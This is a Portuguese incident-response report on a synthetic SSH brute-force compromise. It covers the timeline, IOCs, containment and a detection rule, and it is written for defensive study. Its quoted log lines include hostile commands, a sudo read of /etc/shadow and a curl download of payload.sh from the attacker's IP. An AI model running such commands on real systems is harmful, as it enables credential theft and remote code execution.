# Relatório 01 — Investigação de força bruta SSH com comprometimento

## Resumo executivo

Análise de um log de autenticação SSH (`auth.log`, 377 linhas) de um servidor web identificou um ataque de força bruta bem-sucedido na madrugada de 26/12. Um IP externo realizou 214 tentativas de senha, comprometeu a conta `deploy`, escalou privilégios via `sudo`, leu o arquivo de hashes de senhas (`/etc/shadow`) e baixou um payload de servidor controlado pelo atacante. A sessão maliciosa durou cerca de 15 minutos.

> Cenário sintético criado para fins de estudo e portfólio, baseado em padrões reais de ataque observados em SOCs.

## Escopo e método

- **Fonte:** `auth.log` do servidor `servidor-web` (377 eventos, 26/12).
- **Ferramentas:** terminal Linux — `grep`, `sort`, `uniq`, `head`.
- **Perguntas da investigação:** houve ataque? De onde veio? Conseguiu entrar? O que fez lá dentro?

## Linha do tempo

| Horário | Evento |
|---|---|
| 02:13:00 | Primeira falha de senha (`backup`) a partir de `185.220.101.47` |
| 02:13–02:47 | 214 falhas de senha do mesmo IP, contra 10 usuários |
| 02:47:12 | **Sucesso:** `Accepted password for deploy` a partir do IP atacante |
| 02:47:13 | Sessão aberta para `deploy` |
| 02:49:03 | `sudo /usr/bin/id` — reconhecimento de privilégios |
| 02:49:40 | `sudo /bin/cat /etc/shadow` — leitura dos hashes de senha |
| 02:51:17 | `curl http://185.220.101.47:8080/payload.sh` — download de payload |
| 03:02:55 | Desconexão do atacante |

## Evidências

### 1. Força bruta concentrada em um IP

Contagem de falhas de senha por IP de origem:

```
214 185.220.101.47
  5 192.168.1.15
  2 192.168.1.22
  1 192.168.1.30
```

Os IPs internos somam 8 falhas — padrão compatível com erro de digitação de usuários legítimos. As 214 falhas do IP externo, em 34 minutos e de madrugada, caracterizam força bruta automatizada.

### 2. Usuários alvo: dicionário de contas genéricas

```
30 postgres    21 backup     19 ftpuser
26 oracle      21 admin      18 deploy
22 user        19 test        2 rodolfo
22 ubuntu      19 root        2 maria.silva
                              1 agatha
```

O atacante testou contas de serviço e usuários padrão (`postgres`, `oracle`, `ubuntu`, `root`, `admin`...), incluindo contas inexistentes (`Invalid user oracle`, `Invalid user test`). A conta comprometida, `deploy`, caiu após apenas 18 tentativas — indício de senha fraca ou previsível.

### 3. Comprometimento e pós-exploração

```
Dec 26 02:47:12 servidor-web sshd[2539]: Accepted password for deploy from 185.220.101.47 port 51234 ssh2
Dec 26 02:49:03 servidor-web sshd[2548]: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
Dec 26 02:49:40 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow
Dec 26 02:51:17 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl http://185.220.101.47:8080/payload.sh -o /tmp/payload.sh
Dec 26 03:02:55 servidor-web sshd[2210]: Disconnected from user deploy 185.220.101.47 port 51234
```

A conta `deploy` possuía privilégio de `sudo` sem restrição aparente, o que permitiu ao atacante operar como root imediatamente após o login.

### 4. Tráfego legítimo como linha de base

Os demais logins aceitos ocorreram em horário comercial, com usuários nomeados (`joao.santos`, `rodolfo`, `maria.silva`, `agatha`) a partir de IPs internos e de um IP externo recorrente (`187.44.120.8`), compatível com home office/VPN. O contraste reforça a anomalia da sessão das 02:47.

## Impacto

- **Credenciais de todos os usuários expostas:** com os hashes do `/etc/shadow`, o atacante pode quebrar senhas offline e retornar como qualquer usuário, inclusive administradores.
- **Persistência provável:** o download de `payload.sh` sugere instalação de backdoor ou malware; o servidor deve ser tratado como totalmente comprometido.
- **Privilégio excessivo:** conta de serviço (`deploy`) com `sudo` irrestrito transformou uma senha fraca em acesso root.

## Indicadores de comprometimento (IOCs)

- IP atacante: `185.220.101.47`
- URL do payload: `http://185.220.101.47:8080/payload.sh`
- Conta comprometida: `deploy`
- Janela do ataque: 26/12, 02:13–03:02

## Contenção e resposta recomendadas

1. Isolar o servidor da rede e preservar evidências (imagem forense) antes de qualquer limpeza.
2. Bloquear o IP `185.220.101.47` no firewall e buscar o mesmo IP em outros ativos.
3. Desativar a conta `deploy` e **forçar troca de senha de todos os usuários** (hashes vazaram).
4. Tratar o host como comprometido: reconstruir a partir de imagem limpa em vez de apenas remover o payload.
5. Revisar contas com `sudo`, aplicando privilégio mínimo.

## Prevenção

- Autenticação SSH somente por chave, com senha desativada; MFA quando possível.
- Fail2ban ou equivalente: bloqueio automático após poucas falhas.
- Senhas fortes e únicas para contas de serviço; idealmente, sem login interativo.
- Restringir SSH por VPN ou lista de IPs permitidos; mudar a porta padrão reduz ruído, mas não substitui os itens acima.
- Alerta em tempo real para: muitas falhas por IP, login fora do horário comercial e leitura de `/etc/shadow`.

## Regra de detecção sugerida

Alertar quando um mesmo IP externo gerar **≥ 10 falhas de senha em 5 minutos** ou quando houver **login aceito após ≥ 5 falhas** do mesmo IP — o segundo critério teria detectado este comprometimento no minuto em que ele aconteceu.

## Aprendizados

- Força bruta se reconhece pelo conjunto: volume, horário, IP externo e usuários genéricos/inexistentes.
- "Accepted" depois de muitas falhas é o evento mais importante do log — é a fronteira entre tentativa e invasão.
- Pós-exploração deixa rastros próprios (`sudo`, comandos incomuns, download externo) que contam o impacto real.
- Linha de base do tráfego legítimo é o que permite separar ruído de ataque.
